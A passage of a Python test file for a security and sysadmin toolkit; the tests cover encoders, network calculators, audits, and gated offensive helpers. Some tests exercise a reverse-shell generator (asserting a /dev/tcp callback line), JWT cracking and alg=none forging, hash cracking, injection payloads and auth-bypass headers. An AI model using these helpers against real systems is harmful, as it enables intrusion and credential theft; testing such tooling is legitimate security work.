    assert "3dcccccd" in out and "3fb999999999999a" in out and "+5.55e-18" in out
    assert "1.0 (exact)" in go("float", number="0x3f800000")
    with pytest.raises(ToolError):
        go("float", number="abc")


def test_package_history_runs_or_explains():
    try:
        out = go("package-history", days="30", show="everything")
    except ToolError as e:
        assert "pacman or dpkg" in str(e)
    else:
        assert out.startswith("Since ")


def test_html_text():
    out = go("html-text", data='<style>x{}</style><script>bad()</script><h1>Title</h1><p>Hi <a href="https://a.b/x">there</a> &amp; you</p><ul><li>one</li></ul>')
    assert "# Title" in out and "Hi there [1] & you" in out and "- one" in out and "[1] https://a.b/x" in out and "bad()" not in out
    with pytest.raises(ToolError):
        go("html-text", data=" ")


def test_dns_race_and_mail_transport_reject_bad_input():
    with pytest.raises(ToolError):
        go("dns-race", domain="bad domain", extra="")
    with pytest.raises(ToolError):
        go("dns-race", domain="example.com", extra="not-an-ip")
    with pytest.raises(ToolError):
        go("mail-transport", domain="bad domain")


def test_uuencode_round_trip():
    enc = go("uuencode", data="Cat", mode="encode", name="a.txt")
    assert enc.splitlines()[0] == "begin 644 a.txt" and "#0V%T" in enc and enc.endswith("end")
    assert go("uuencode", data=enc, mode="decode", name="").endswith("Cat")
    with pytest.raises(ToolError):
        go("uuencode", data="begin 644 x\nend", mode="decode", name="")


def test_kernel_modules_runs_or_explains():
    try:
        out = go("kernel-modules", sort="size")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert "loaded" in out or "No loadable" in out


def test_scripts(tmp_path):
    (tmp_path / "a.sh").write_bytes(b"#!/bin/sh\r\necho hi\r\n")
    (tmp_path / "ok.py").write_bytes(b"#!/usr/bin/env python3\nprint(1)\n")
    (tmp_path / "ok.py").chmod(0o755)
    out = go("scripts", folder=str(tmp_path))
    assert out.startswith("scripts        2\nwith findings  1")
    assert "CRLF line endings" in out and "no set -e" in out and "ok.py" not in out


def test_base45_rfc_vectors():
    assert go("base45", data="AB", mode="encode") == "BB8"
    assert go("base45", data="Hello!!", mode="encode") == "%69 VD92EX0"
    assert go("base45", data="QED8WEX0", mode="decode") == "ietf!"
    with pytest.raises(ToolError):
        go("base45", data="GGW", mode="decode")


def test_mtu():
    out = go("mtu", mtu="1500", layers="pppoe, wireguard")
    assert "inner MTU                            1432" in out and "1392" in out
    with pytest.raises(ToolError):
        go("mtu", mtu="1500", layers="nope")


def test_open_files_runs_or_explains():
    try:
        out = go("open-files", show="top 30")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert "system limit" in out


def test_bdp():
    out = go("bdp", bandwidth="100", rtt="100", loss="1")
    assert "1.2 MB" in out and "5.2 Mbit/s" in out and any(ln.startswith("one connection") and ln.endswith(" 1.4 Mbit/s") for ln in out.splitlines())
    with pytest.raises(ToolError):
        go("bdp", bandwidth="0", rtt="10", loss="0")


def test_stuck_processes_runs_or_explains():
    try:
        out = go("stuck-processes", show="zombies and stuck")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert out.startswith("No zombies") or "state" in out


def test_bencode():
    out = go("bencode", data="d4:spaml1:a1:be3:numi42ee", input="text")
    assert '"spam": [' in out and '"num": 42' in out
    assert "<3 bytes" in go("bencode", data="333a3a" + "ff0102", input="hex")
    with pytest.raises(ToolError):
        go("bencode", data="d4:spam", input="text")


def test_redact():
    log = ("user bob@example.com from 192.168.1.10 mac aa:bb:cc:dd:ee:ff\n"
           "again bob@example.com, password=hunter22 card 4111 1111 1111 1111\n"
           "iban HU42117730161111101800000000 ipv6 2001:db8::1 path /home/bob/x at 12:30:45 tel +36 30 123 4567")
    out = go("redact", data=log, style="numbered labels")
    for leaked in ("bob@example.com", "192.168.1.10", "aa:bb:cc", "hunter22", "4111", "HU42", "2001:db8", "/home/bob", "123 4567"):
        assert leaked not in out
    assert out.count("[EMAIL-1]") == 2 and "12:30:45" in out and "/home/[USER-1]/x" in out


def test_cpu_vulnerabilities_runs_or_explains():
    try:
        out = go("cpu-vulnerabilities")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert "microcode" in out


def test_archive_audit(tmp_path):
    import tarfile
    import zipfile

    good = tmp_path / "good.zip"
    with zipfile.ZipFile(good, "w") as z:
        z.writestr("dir/a.txt", "hello")
    assert "safe to extract" in go("archive-audit", path=str(good))
    bad = tmp_path / "bad.zip"
    with zipfile.ZipFile(bad, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("../evil.sh", "x")
        z.writestr("big.bin", b"\0" * 5_000_000)
    out = go("archive-audit", path=str(bad))
    assert "zip slip" in out and "zip bomb" in out
    t = tmp_path / "links.tar"
    with tarfile.open(t, "w") as tar:
        info = tarfile.TarInfo("passwd")
        info.type, info.linkname = tarfile.SYMTYPE, "/etc/passwd"
        tar.addfile(info)
    assert "absolute link" in go("archive-audit", path=str(t))
    (tmp_path / "x.txt").write_bytes(b"not an archive")
    with pytest.raises(ToolError):
        go("archive-audit", path=str(tmp_path / "x.txt"))


def test_env_example(tmp_path):
    env = tmp_path / ".env"
    env.write_bytes(b"# database\nAPI_KEY=abc123\nPORT=8080\nDEBUG=true\nexport DB_URL='postgres://u:p@h/db'\nNAME=shop # comment\n\n")
    out = go("env-example", path=str(env))
    assert out.splitlines()[:6] == ["# database", "API_KEY=", "PORT=8080", "DEBUG=true", "export DB_URL=", "NAME="]
    assert "abc123" not in out and "postgres" not in out and "3 values removed, 2 harmless" in out


def test_bech32():
    out = go("bech32", data="BC1QW508D6QEJXTDG4Y5R3ZARVARY0C5XW7KV8F3T4", mode="decode", hrp="")
    assert "P2WPKH" in out and "751e76e8199196d454941c45d1b3a323f1433bd6" in out and re.search(r"variant\s+bech32\n", out)
    tr = go("bech32", data="bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0", mode="decode", hrp="")
    assert "Taproot" in tr and "bech32m" in tr and "79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798" in tr
    hexkey = "3bf0c63fcb93463407af97a5e5ee64fa883d107ef9e558472c4eb9aaaefa459d"
    npub = go("bech32", data=hexkey, mode="encode bech32", hrp="npub")
    assert npub == "npub180cvv07tjdrrgpa0j7j7tmnyl2yr6yr7l8j4s3evf6u64th6gkwsyjh6w6"
    assert hexkey in go("bech32", data=npub, mode="decode", hrp="") and "Nostr public key" in go("bech32", data=npub, mode="decode", hrp="")
    for bad in ("npub180cvv07tjdrrgpa0j7j7tmnyl2yr6yr7l8j4s3evf6u64th6gkwsyjh6w7", "Npub1abc", "hello"):
        with pytest.raises(ToolError):
            go("bech32", data=bad, mode="decode", hrp="")


def test_wifi_channels():
    assert "2437 MHz" in go("wifi-channels", channel="6", band="2.4")
    assert "do not overlap" in go("wifi-channels", channel="11", band="2.4")
    assert "every other channel" in go("wifi-channels", channel="3", band="2.4")
    assert "DFS" in go("wifi-channels", channel="52", band="5")
    assert "preferred-scanning" in go("wifi-channels", channel="5", band="6")
    with pytest.raises(ToolError):
        go("wifi-channels", channel="15", band="2.4")


def test_wps_pin():
    assert go("wps-pin", pin="1234567").endswith("12345670")
    assert "valid" in go("wps-pin", pin="12345670")
    assert "wrong checksum" in go("wps-pin", pin="12345671")
    with pytest.raises(ToolError):
        go("wps-pin", pin="12")


def test_rf_link():
    out = go("rf-link", dbm="20", gain="3", freq="2437", sensitivity="-80")
    assert "23 dBm" in out and "100 mW" in out and "km" in out
    assert "no link" in go("rf-link", dbm="-100", gain="0", freq="2437", sensitivity="-80")


def test_mac_type():
    assert "globally unique" in go("mac-type", data="00:11:22:33:44:55")
    assert "randomised" in go("mac-type", data="aa:bb:cc:dd:ee:ff")
    assert "multicast" in go("mac-type", data="01:00:5e:00:00:fb")
    assert "not a 12" in go("mac-type", data="xy:zz")


def test_airodump(tmp_path):
    csv = ("BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, Authentication, Power, beacons, IV, LAN IP, ID-length, ESSID, Key\n"
           "AA:BB:CC:00:00:01, t, t, 6, 130, OPN, , , -40, 10, 0, 0.0.0.0, 7, FreeWifi, \n"
           "AA:BB:CC:00:00:02, t, t, 11, 130, WPA2, CCMP, PSK, -55, 10, 0, 0.0.0.0, 4, Home, \n"
           "AA:BB:CC:00:00:03, t, t, 1, 130, WPA2, CCMP, PSK, -70, 10, 0, 0.0.0.0, 4, Home, \n"
           "\n"
           "Station MAC, First time seen, Last time seen, Power, packets, BSSID, Probed ESSIDs\n"
           "11:22:33:44:55:66, t, t, -50, 20, AA:BB:CC:00:00:02, coffeeshop, airport\n")
    p = tmp_path / "dump-01.csv"
    p.write_text(csv)
    out = go("airodump", path=str(p))
    assert "3 access points, 1 clients" in out
    assert "open networks: FreeWifi" in out
    assert "evil twin" in out and "Home" in out
    assert "coffeeshop" in out


def test_wpa_hash():
    assert "PMKID" in go("wpa-hash", data="WPA*01*abc*aabbccddeeff*112233445566*48656c6c6f")
    assert "aa:bb:cc:dd:ee:ff" in go("wpa-hash", data="WPA*01*abc*aabbccddeeff*112233445566*48656c6c6f")
    out = go("wpa-hash", data="WPA*02*mic*aabbccddeeff*112233445566*4e6574*x*y*02")
    assert "handshake" in out and "Net" in out and "M2+M3" in out
    with pytest.raises(ToolError):
        go("wpa-hash", data="not a hash")


def test_tcp_flags():
    assert "SYN-ACK" in go("tcp-flags", flags="SYN ACK")
    assert "XMAS" in go("tcp-flags", flags="FPU")
    assert "NULL" in go("tcp-flags", flags="0x00")
    assert "closed" in go("tcp-flags", flags="RST ACK")
    with pytest.raises(ToolError):
        go("tcp-flags", flags="ZZZ")


def test_header_audit():
    out = go("header-audit", data="HTTP/2 200\nServer: nginx/1.18.0\nSet-Cookie: id=abc; Path=/\nAccess-Control-Allow-Origin: *\nAccess-Control-Allow-Credentials: true")
    assert "missing content-security-policy" in out
    assert "leaks a version" in out
    assert "any origin with credentials" in out
    assert "cookie missing" in out
    assert "Protected: HSTS" in go("header-audit", data="Strict-Transport-Security: max-age=63072000\nServer: x")
    with pytest.raises(ToolError):
        go("header-audit", data="nothing here")


def test_subnet_split():
    out = go("subnet-split", network="10.0.0.0/24", into="/26")
    assert "4 subnets of /26" in out and "10.0.0.64/26" in out
    assert go("subnet-split", network="10.0.0.0/24", into="4") == out
    with pytest.raises(ToolError):
        go("subnet-split", network="10.0.0.0/24", into="/23")


def test_cidr_merge():
    out = go("cidr-merge", data="192.168.1.0/25\n192.168.1.128/25\n10.0.0.1")
    assert "192.168.1.0/24" in out and "10.0.0.1/32" in out
    assert "192.168.0.0/24" in go("cidr-merge", data="192.168.0.0-192.168.0.255")
    with pytest.raises(ToolError):
        go("cidr-merge", data="not-an-ip")


GREP_XML = ('<?xml version="1.0"?><nmaprun><host><address addr="10.0.0.5"/>'
            '<ports><port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="8.9"/></port>'
            '<port protocol="tcp" portid="80"><state state="open"/><service name="http"/></port>'
            '<port protocol="tcp" portid="443"><state state="closed"/></port></ports></host></nmaprun>')
GREP_XML2 = ('<?xml version="1.0"?><nmaprun><host><address addr="10.0.0.5"/>'
             '<ports><port protocol="tcp" portid="22"><state state="open"/><service name="ssh"/></port>'
             '<port protocol="tcp" portid="3306"><state state="open"/><service name="mysql"/></port></ports></host></nmaprun>')


def test_nmap_grep(tmp_path):
    p = tmp_path / "scan.xml"
    p.write_text(GREP_XML)
    out = go("nmap-grep", path=str(p))
    assert "10.0.0.5" in out and "22/tcp" in out and "OpenSSH 8.9" in out
    assert "443" not in out


def test_nmap_diff(tmp_path):
    a, b = tmp_path / "a.xml", tmp_path / "b.xml"
    a.write_text(GREP_XML)
    b.write_text(GREP_XML2)
    out = go("nmap-diff", old=str(a), new=str(b))
    assert "3306/tcp opened" in out and "80/tcp closed" in out


def test_network_probes_gated():
    for tid, kw in [("banner-grab", {"target": "example.com:22", "send": ""}),
                    ("zone-transfer", {"domain": "example.com"}),
                    ("reverse-sweep", {"range": "192.168.1.0/30"})]:
        with pytest.raises(ToolError):
            go(tid, allowed="no", **kw)
    with pytest.raises(ToolError):
        go("banner-grab", target="no-port", send="", allowed="yes")
    with pytest.raises(ToolError):
        go("reverse-sweep", range="10.0.0.0/8", allowed="yes")


def test_hash_id():
    out = go("hashcat-mode", data="5f4dcc3b5aa765d61d8327deb882cf99")
    assert "MD5, NTLM" in out
    assert "SHA-1" in go("hashcat-mode", data="5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8")
    assert "bcrypt" in go("hashcat-mode", data="$2y$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy")
    assert "3200" in go("hashcat-mode", data="$2y$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy")


def test_jwt_audit():
    out = go("jwt-audit", allowed="yes", data="eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4ifQ.")
    assert "alg is 'none'" in out and "no exp" in out
    hs = go("jwt-audit", allowed="yes", data="eyJhbGciOiJIUzI1NiJ9.eyJleHAiOjF9.sig")
    assert "HMAC" in hs and "expired" in hs
    with pytest.raises(ToolError):
        go("jwt-audit", allowed="yes", data="only.two")
    with pytest.raises(ToolError):
        go("jwt-audit", allowed="no", data="a.b.c")


def test_ntlm():
    out = go("ntlm", allowed="yes", data="password")
    assert "8846f7eaee8fb117ad06bdd830b7586c" in out
    assert "066ddfd4ef0e9cd7c256fe77191ef43c" in go("ntlm", allowed="yes", data="hello")
    with pytest.raises(ToolError):
        go("ntlm", allowed="no", data="x")


def test_crack_time():
    out = go("crack-time", allowed="yes", data="hunter2")
    assert "36-symbol" in out and "years" in out
    with pytest.raises(ToolError):
        go("crack-time", allowed="no", data="x")


def test_cvss():
    assert "9.8" in go("cvss", vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H")
    assert "Critical" in go("cvss", vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H")
    assert "6.1" in go("cvss", vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N")
    assert "0.0" in go("cvss", vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N")
    with pytest.raises(ToolError):
        go("cvss", vector="CVSS:3.1/AV:N")


def test_default_creds():
    assert "admin" in go("default-creds", product="tp-link")
    assert "jenkins" in go("default-creds", product="jenkins")
    assert "Known:" in go("default-creds", product="nonexistent-xyz")


def test_secret_scan():
    out = go("secret-scan", data='key="AKIAIOSFODNN7EXAMPLE"')
    assert "AWS key" in out
    assert "No secrets" in go("secret-scan", data="just some words here")


def test_url_risk():
    out = go("url-risk", data="http://paypal.com.secure-login.tk/verify")
    assert "high" in out and "cheap TLD" in out
    assert "@" in go("url-risk", data="http://good.example@evil.example/")
    assert "clean" in go("url-risk", data="https://example.com/page")


def test_payloads():
    out = go("payloads", kind="ssti", allowed="yes")
    assert "{{7*7}}" in out
    with pytest.raises(ToolError):
        go("payloads", kind="xss", allowed="no")


def test_wordlist_mutate():
    out = go("wordlist-mutate", data="admin", years="recent (2015-2026)", allowed="yes")
    assert "Admin" in out and "4dm1n" in out and "admin2024" in out
    with pytest.raises(ToolError):
        go("wordlist-mutate", data="", years="none", allowed="yes")


def test_rot():
    assert "Hello World" in go("rot", data="Uryyb Jbeyq", shift="13")
    assert "ROT13: Hello" in go("rot", data="Uryyb", shift="")
    with pytest.raises(ToolError):
        go("rot", data="x", shift="abc")


def test_entropy_string():
    assert "repetitive" in go("entropy-string", data="aaaaaaaa")
    assert "random or encrypted" in go("entropy-string", data="xV9$kL2@mQ7!zR4&bN1^pW8*")


def test_base_detect():
    out = go("base-detect", data="SGVsbG8gd29ybGQ=")
    assert "Base64" in out and "Hello world" in out
    assert "hex" in go("base-detect", data="48656c6c6f")


def test_timestamp_decode():
    out = go("timestamp-decode", value="1700000000")
    assert "2023-11-14" in out and "Unix seconds" in out
    with pytest.raises(ToolError):
        go("timestamp-decode", value="abc")


def test_uuid_decode():
    assert "2024-05-12" in go("uuid-decode", value="018f6c1a-7b2e-7c3d-8e4f-123456789abc")
    assert "random" in go("uuid-decode", value="f47ac10b-58cc-4372-a567-0e02b2c3d479")
    with pytest.raises(ToolError):
        go("uuid-decode", value="not-a-uuid")


def test_magic_bytes():
    assert "PNG image" in go("magic-bytes", data="89504e470d0a1a0a")
    assert "PDF" in go("magic-bytes", data="255044462d")
    assert "No known signature" in go("magic-bytes", data="00010203")


def test_pem_info():
    out = go("pem-info", data="-----BEGIN CERTIFICATE-----\naGVsbG8=\n-----END CERTIFICATE-----")
    assert "CERTIFICATE" in out and "5 bytes" in out
    assert "private key" in go("pem-info", data="-----BEGIN RSA PRIVATE KEY-----\naGVsbG8=\n-----END RSA PRIVATE KEY-----")
    with pytest.raises(ToolError):
        go("pem-info", data="no blocks")


def test_charset_convert():
    out = go("charset-convert", data="A")
    assert "UTF-8" in out and "41" in out


def test_rail_fence():
    enc = go("rail-fence", data="WEAREDISCOVEREDFLEEATONCE", rails="3", mode="encode")
    assert enc == "WECRLTEERDSOEEFEAOCAIVDEN"
    assert go("rail-fence", data=enc, rails="3", mode="decode") == "WEAREDISCOVEREDFLEEATONCE"
    with pytest.raises(ToolError):
        go("rail-fence", data="ab", rails="5", mode="encode")


def test_spf_check():
    many = "v=spf1 " + " ".join(f"include:x{i}.com" for i in range(11)) + " ~all"
    assert "11 DNS-lookup" in go("spf-check", data=many)
    assert "+all lets anyone" in go("spf-check", data="v=spf1 +all")
    assert "Looks sound" in go("spf-check", data="v=spf1 include:_spf.google.com -all")
    with pytest.raises(ToolError):
        go("spf-check", data="not spf")


def test_dmarc_check():
    assert "only monitors" in go("dmarc-check", data="v=DMARC1; p=none; rua=mailto:x@y")
    assert "Enforcing" in go("dmarc-check", data="v=DMARC1; p=reject; rua=mailto:x@y")
    with pytest.raises(ToolError):
        go("dmarc-check", data="v=spf1")


def test_dkim_parse():
    assert "too weak" in go("dkim-parse", data="v=DKIM1; k=rsa; p=MEgCQQ==")
    assert "revoked" in go("dkim-parse", data="v=DKIM1; k=rsa; p=")
    with pytest.raises(ToolError):
        go("dkim-parse", data="v=DKIM1; k=rsa")


def test_favicon_hash():
    from ego.tools.domain import _murmur3_32
    assert _murmur3_32(b"hello") == 613153351
    assert _murmur3_32(b"foo") == -156908512
    out = go("favicon-hash", data="aGVsbG8=")
    assert "http.favicon.hash:" in out
    with pytest.raises(ToolError):
        go("favicon-hash", data="!!!!")


def test_domain_network_tools_validate():
    for tid in ("cert-transparency", "well-known", "dns-bruteforce"):
        with pytest.raises(ToolError):
            go(tid, domain="not a domain!!")


def _lsb_png(p, msg):
    from PIL import Image
    data = msg + b"\x00"
    bits = [(byte >> i) & 1 for byte in data for i in range(7, -1, -1)]
    img = Image.new("RGB", (16, 16), (100, 120, 140))
    flat = [c for px in img.getdata() for c in px]
    for i, b in enumerate(bits):
        flat[i] = (flat[i] & ~1) | b
    it = iter(flat)
    img.putdata([(next(it), next(it), next(it)) for _ in range(256)])
    img.save(p)


def test_lsb_stego(tmp_path):
    png = tmp_path / "s.png"
    _lsb_png(png, b"FLAG{found}")
    assert "FLAG{found}" in go("lsb-stego", path=str(png), bits="1")


def test_carve(tmp_path):
    png = tmp_path / "s.png"
    _lsb_png(png, b"x")
    blob = tmp_path / "a.bin"
    blob.write_bytes(png.read_bytes() + b"PK\x03\x04" + b"y" * 20)
    out = go("carve", path=str(blob))
    assert "PNG" in out and "ZIP/Office" in out and "appended or embedded" in out


def test_file_type(tmp_path):
    real = tmp_path / "real.png"
    _lsb_png(real, b"x")
    fake = tmp_path / "fake.txt"
    fake.write_bytes(real.read_bytes())
    out = go("file-type", path=str(fake))
    assert "PNG image" in out and "disguised" in out


def test_eml(tmp_path):
    m = tmp_path / "m.eml"
    m.write_text("From: a@evil.test\nTo: b@good.test\nSubject: hi\nReceived: from x by y; Mon\n"
                 "Authentication-Results: mx; spf=fail dkim=none\n\nvisit http://evil.test/pay\n")
    out = go("eml", path=str(m))
    assert "a@evil.test" in out and "spf=fail" in out and "did not pass" in out
    assert "http://evil.test/pay" in out


def test_dir_hashes(tmp_path):
    (tmp_path / "a.txt").write_text("hello")
    (tmp_path / "b.txt").write_text("world")
    out = go("dir-hashes", path=str(tmp_path), algo="sha256")
    assert "2 files" in out and "a.txt" in out and "b.txt" in out
    assert "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824" in out


@pytest.mark.skipif(__import__("os").name == "nt", reason="Linux only")
def test_symlinks(tmp_path):
    (tmp_path / "ok.lnk").symlink_to(tmp_path / "a.txt")
    (tmp_path / "a.txt").write_text("x")
    (tmp_path / "bad.lnk").symlink_to("/etc/passwd")
    out = go("symlinks", path=str(tmp_path))
    assert "bad.lnk" in out and "sensitive path" in out


@pytest.mark.skipif(__import__("os").name == "nt", reason="Linux only")
def test_user_groups():
    out = go("user-groups")
    assert "groups" in out


def test_ld_preload():
    out = go("ld-preload")
    assert "LD_PRELOAD" in out and "ld.so.preload" in out


def test_nfs_exports(tmp_path):
    e = tmp_path / "exports"
    e.write_text("/srv/share *(rw,no_root_squash)\n/data 10.0.0.0/24(ro)\n")
    out = go("nfs-exports", path=str(e))
    assert "exported to everyone" in out and "no_root_squash" in out


def test_login_defs():
    out = go("login-defs")
    assert "login.defs" in out or "setting" in out


def test_env_audit():
    out = go("env-audit")
    assert "variables" in out


def test_htpasswd():
    from ego.tools.generate import _apr1
    assert _apr1(b"myPassword", b"abcdefgh") == "$apr1$abcdefgh$EfExgQSMBXioDhIVk8IOb1"
    out = go("htpasswd-make", user="bob", password="pw", algo="SHA-1")
    assert out.startswith("bob:{SHA}")
    assert go("htpasswd-make", user="bob", password="pw", algo="apr1 (MD5)").startswith("bob:$apr1$")
    with pytest.raises(ToolError):
        go("htpasswd-make", user="a:b", password="x", algo="SHA-1")


def test_jwt_sign():
    out = go("jwt-sign", claims='{"sub":"x"}', secret="k", alg="HS256")
    token = out.split("\n")[0]
    assert token.count(".") == 2
    assert "x" in go("jwt", token=token)
    with pytest.raises(ToolError):
        go("jwt-sign", claims="not json", secret="k", alg="HS256")


def test_basic_auth():
    out = go("basic-auth", data="admin:s3cr3t", mode="encode")
    assert "YWRtaW46czNjcjN0" in out
    dec = go("basic-auth", data="YWRtaW46czNjcjN0", mode="decode")
    assert "admin" in dec and "s3cr3t" in dec
    with pytest.raises(ToolError):
        go("basic-auth", data="noseparator", mode="encode")


def test_reverse_shell():
    out = go("reverse-shell", host="10.0.0.1", port="4444", shell="bash", allowed="yes")
    assert "/dev/tcp/10.0.0.1/4444" in out
    with pytest.raises(ToolError):
        go("reverse-shell", host="10.0.0.1", port="4444", shell="bash", allowed="no")
    with pytest.raises(ToolError):
        go("reverse-shell", host="10.0.0.1", port="99999", shell="bash", allowed="yes")


def test_secret_split():
    out = go("secret-split", data="topsecret", shares="3", mode="split")
    shares = [ln for ln in out.splitlines() if re.fullmatch(r"[0-9a-f]+", ln)]
    assert len(shares) == 3
    combined = go("secret-split", data="\n".join(shares), shares="3", mode="combine")
    assert "topsecret" in combined
    with pytest.raises(ToolError):
        go("secret-split", data="x", shares="1", mode="split")


def test_json_flatten():
    out = go("json-flatten", data='{"a":{"b":[1,2]},"c":"x"}')
    assert "a.b.0" in out and "1" in out and "c" in out


def test_query_string():
    out = go("query-string", data="https://x.com/p?a=1&b=2&a=3&items[]=5")
    assert "parameter" in out and "pollution" in out and "items[]" in out
    with pytest.raises(ToolError):
        go("query-string", data="https://x.com/")


def test_json_merge():
    out = go("json-merge", data='{"a":1,"b":{"x":1}}', other='{"b":{"y":2},"c":3}')
    obj = json.loads(out)
    assert obj == {"a": 1, "b": {"x": 1, "y": 2}, "c": 3}


def test_csv_select():
    out = go("csv-select", data="name,age,city\nbob,30,NY\namy,25,LA", columns="name,city")
    assert out.splitlines() == ["name,city", "bob,NY", "amy,LA"]
    assert go("csv-select", data="a,b,c\n1,2,3", columns="3,1").splitlines()[0] == "c,a"
    with pytest.raises(ToolError):
        go("csv-select", data="a,b\n1,2", columns="nope")


def test_json_escape():
    assert go("json-escape", data='say "hi"', mode="escape") == '"say \\"hi\\""'
    assert go("json-escape", data='"line\\nbreak"', mode="unescape") == "line\nbreak"


def test_wordlist():
    out = go("wordlist", data="the quick brown fox the lazy dog quick", minlen="3", case="lowercase")
    assert "6 unique words" in out and "the" in out and "quick" in out


def test_frequency_analysis():
    out = go("frequency-analysis", data="WKLV LV D WHVW")
    assert "letter" in out and "shift of 18" in out
    with pytest.raises(ToolError):
        go("frequency-analysis", data="1234 !!!")


def test_usernames():
    out = go("usernames", data="John Doe", domain="corp.com")
    assert "jdoe@corp.com" in out and "john.doe@corp.com" in out
    assert "jdoe" in go("usernames", data="John Doe", domain="")
    with pytest.raises(ToolError):
        go("usernames", data="", domain="")


def test_gtfobins():
    out = go("gtfobins", binary="tar")
    assert "checkpoint-action" in out
    assert "Known binaries" in go("gtfobins", binary="nosuchbin")


def _mk_jwt(secret, alg="HS256"):
    import base64 as b, hashlib, hmac, json as j
    def e(x):
        return b.urlsafe_b64encode(x).rstrip(b"=").decode()
    h = e(j.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    p = e(j.dumps({"u": 1}, separators=(",", ":")).encode())
    mod = {"HS256": hashlib.sha256}[alg]
    sig = e(hmac.new(secret.encode(), f"{h}.{p}".encode(), mod).digest())
    return f"{h}.{p}.{sig}"


def test_jwt_crack():
    assert 'Secret found: "secret"' in go("jwt-crack", data=_mk_jwt("secret"), wordlist="", allowed="yes")
    assert "none matched" in go("jwt-crack", data=_mk_jwt("Zx9#longrandom!!"), wordlist="", allowed="yes")
    with pytest.raises(ToolError):
        go("jwt-crack", data="a.b.c", wordlist="", allowed="no")


def test_jwt_forge():
    tok = _mk_jwt("secret")
    out = go("jwt-forge", data=tok, set="role=admin", allowed="yes")
    assert "alg=none" in out
    header, payload, sig = out.split("\n")[2].split(":", 1)[1].strip().split(".")
    import base64
    claims = json.loads(base64.urlsafe_b64decode(payload + "=="))
    assert claims.get("role") == "admin"


def test_hash_crack():
    assert 'Cracked: "password"' in go("hash-crack", hash="5f4dcc3b5aa765d61d8327deb882cf99", algo="auto", wordlist="", allowed="yes")
    assert 'Cracked: "password"' in go("hash-crack", hash="8846f7eaee8fb117ad06bdd830b7586c", algo="ntlm", wordlist="", allowed="yes")
    assert "no match" in go("hash-crack", hash="0" * 32, algo="md5", wordlist="", allowed="yes")
    with pytest.raises(ToolError):
        go("hash-crack", hash="xyz", algo="md5", wordlist="", allowed="yes")


def test_cipher_suite():
    assert "RC4 is broken" in go("cipher-suite", data="0x0005")
    assert "A modern, strong suite" in go("cipher-suite", data="TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256")


def test_dorks_and_headers():
    assert "Shodan" in go("dorks", domain="example.com", allowed="yes")
    assert "X-Forwarded-For" in go("auth-bypass-headers", allowed="yes")
    with pytest.raises(ToolError):
        go("dorks", domain="example.com", allowed="no")


def test_ip_facts():
    out = go("ip-facts", ip="100.64.0.1")
    assert "carrier-grade NAT" in out and "in-addr.arpa" in out
    assert "private" in go("ip-facts", ip="192.168.1.5")
    assert "public" in go("ip-facts", ip="8.8.8.8")
    with pytest.raises(ToolError):
        go("ip-facts", ip="nope")


def test_ip_int():
    out = go("ip-int", data="127.0.0.1")
    assert "2130706433" in out and "0x7f000001" in out
    assert "127.0.0.1" in go("ip-int", data="2130706433")
    with pytest.raises(ToolError):
        go("ip-int", data="not-an-ip")


def test_subnet_hosts():
    out = go("subnet-hosts", cidr="192.168.1.0/29")
    assert "192.168.1.1" in out and "192.168.1.6" in out and "6 usable hosts" in out
    with pytest.raises(ToolError):
        go("subnet-hosts", cidr="10.0.0.0/8")


def test_bpf_filter():
    out = go("bpf-filter", host="10.0.0.0/8", port="443", proto="tcp", dir="to host")
    assert "tcp and dst net 10.0.0.0/8 and port 443" in out
    assert "portrange 80-90" in go("bpf-filter", host="", port="80-90", proto="udp", dir="both")
    with pytest.raises(ToolError):
        go("bpf-filter", host="", port="", proto="any", dir="both")


def test_url_parse():
    out = go("url-parse", url="https://user:pass@1.2.3.4:8443/a?x=1#f")
    assert "credentials are embedded" in out and "raw IP address" in out and "non-standard port 8443" in out
    with pytest.raises(ToolError):
        go("url-parse", url="just text")


def test_raw_http():
    out = go("raw-http", method="POST", url="https://example.com/api", headers="X-Test: 1", body='{"a":1}')
    assert "POST /api HTTP/1.1" in out and "Host: example.com" in out and "Content-Length: 7" in out
    with pytest.raises(ToolError):
        go("raw-http", method="GET", url="/no-host", headers="", body="")


def test_percent_variants():
    out = go("percent-variants", data="../x")
    assert "%2E%2E%2F%78" in out and "%252E" in out


def test_unescape():
    assert go("unescape", data=r"%2e%2e%2f\x65\x74\x63&#47;passwd") == "../etc/passwd"
    assert "No recognised" in go("unescape", data="plain text")


def test_sqlite_tables(tmp_path):
    import sqlite3
    db = tmp_path / "t.db"
    con = sqlite3.connect(db)
    con.execute("CREATE TABLE users(id INTEGER, name TEXT)")
    con.execute("INSERT INTO users VALUES (1, 'bob')")
    con.commit()
    con.close()
    out = go("sqlite-tables", path=str(db))
    assert "users" in out and "name" in out and "1 tables" in out
    with pytest.raises(ToolError):
        bad = tmp_path / "x.db"
        bad.write_text("not a database")
        go("sqlite-tables", path=str(bad))


def test_file_times(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("hi")
    out = go("file-times", path=str(f))
    assert "modified (mtime)" in out


def test_file_base64(tmp_path):
    f = tmp_path / "a.txt"
    f.write_bytes(b"hi")
    out = go("file-base64", path=str(f))
    assert "aGk=" in out and "data:text/plain;base64,aGk=" in out


def test_office_meta(tmp_path):
